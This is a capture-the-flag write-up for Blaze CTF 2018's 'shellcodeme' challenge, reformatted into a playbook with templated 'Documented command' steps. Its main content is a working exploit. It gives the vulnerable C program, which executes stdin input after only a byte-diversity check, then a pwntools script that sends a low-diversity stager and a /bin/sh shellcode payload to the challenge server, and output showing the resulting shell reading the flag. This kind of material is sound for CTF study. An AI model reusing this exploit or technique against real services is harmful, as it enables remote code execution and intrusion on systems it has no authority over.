# shellcodeme (pwn-420)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-40378055A48D4903`
> Repository: ByteBandits/writeups
> Original path: blaze-ctf-2018/pwn/shellcodeme/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/blaze-ctf-2018/pwn/shellcodeme/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Blaze CTF 2018
**Difficulty:** 

## Description

Public blaze ctf 2018 write-up for shellcodeme (pwn-420).

## Concept

Reproduce the documented solution for shellcodeme (pwn-420) and recover the flag.

## Objective

Reproduce the documented solution for shellcodeme (pwn-420) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Can you please smoke this?

nc shellcodeme.420blaze.in 420

Author : aweinstock

Solves : ~60

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
// gcc -zexecstack -Os shellcodeme.c -o shellcodeme
#include 
#include 
#include 
#include 

#define BUF_SIZE (0x4096 & ~(getpagesize()-1))

int main() {
    setbuf(stdout, NULL);
    unsigned char seen[257], *p, *buf;
    void (*f)(void);
    memset(seen, 0, sizeof seen);
    buf = mmap(0, BUF_SIZE, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    puts("Shellcode?");
    fgets(buf, BUF_SIZE, stdin);
    fflush(stdin);
    for(p=buf; *p != '\n'; p++) {
        seen[256] += !seen[*p];
        seen[*p] |= 1;
    }
    if(seen[256] > 7) {
        puts("Shellcode too diverse.");
        _exit(1);
    } else {
        *(void**)(&f) = (void*)buf;
        f();
        _exit(0);
    }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
for(p=buf; *p != '\n'; p++) {
        seen[256] += !seen[*p];
        seen[*p] |= 1;
    }
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```text
from pwn import *

context(arch='amd64', os='linux', log_level='info')

payload = asm("pop rbx; "+("dec rbx; "*(0x72f-0x6d2))+("push rbx; "*64)+"inc rsp; jmp rbx")
payload2 = asm(shellcraft.amd64.linux.sh())+"".join(map(chr, range(100,157)))

s = remote("shellcodeme.420blaze.in",420)
raw_input()

s.sendline(payload)
s.sendline(payload2)

s.interactive()
s.close()
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
python shellcodeme.py
[+] Opening connection to shellcodeme.420blaze.in on port 420: Done

[*] Switching to interactive mode
Shellcode?
id
uid=1000(shellcodeme) gid=1000(shellcodeme) groups=1000(shellcodeme)
cat flag
<REDACTED_FLAG>
$
[*] Closed connection to shellcodeme.420blaze.in port 420
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `blaze-ctf-2018/pwn/shellcodeme/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/blaze-ctf-2018/pwn/shellcodeme/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
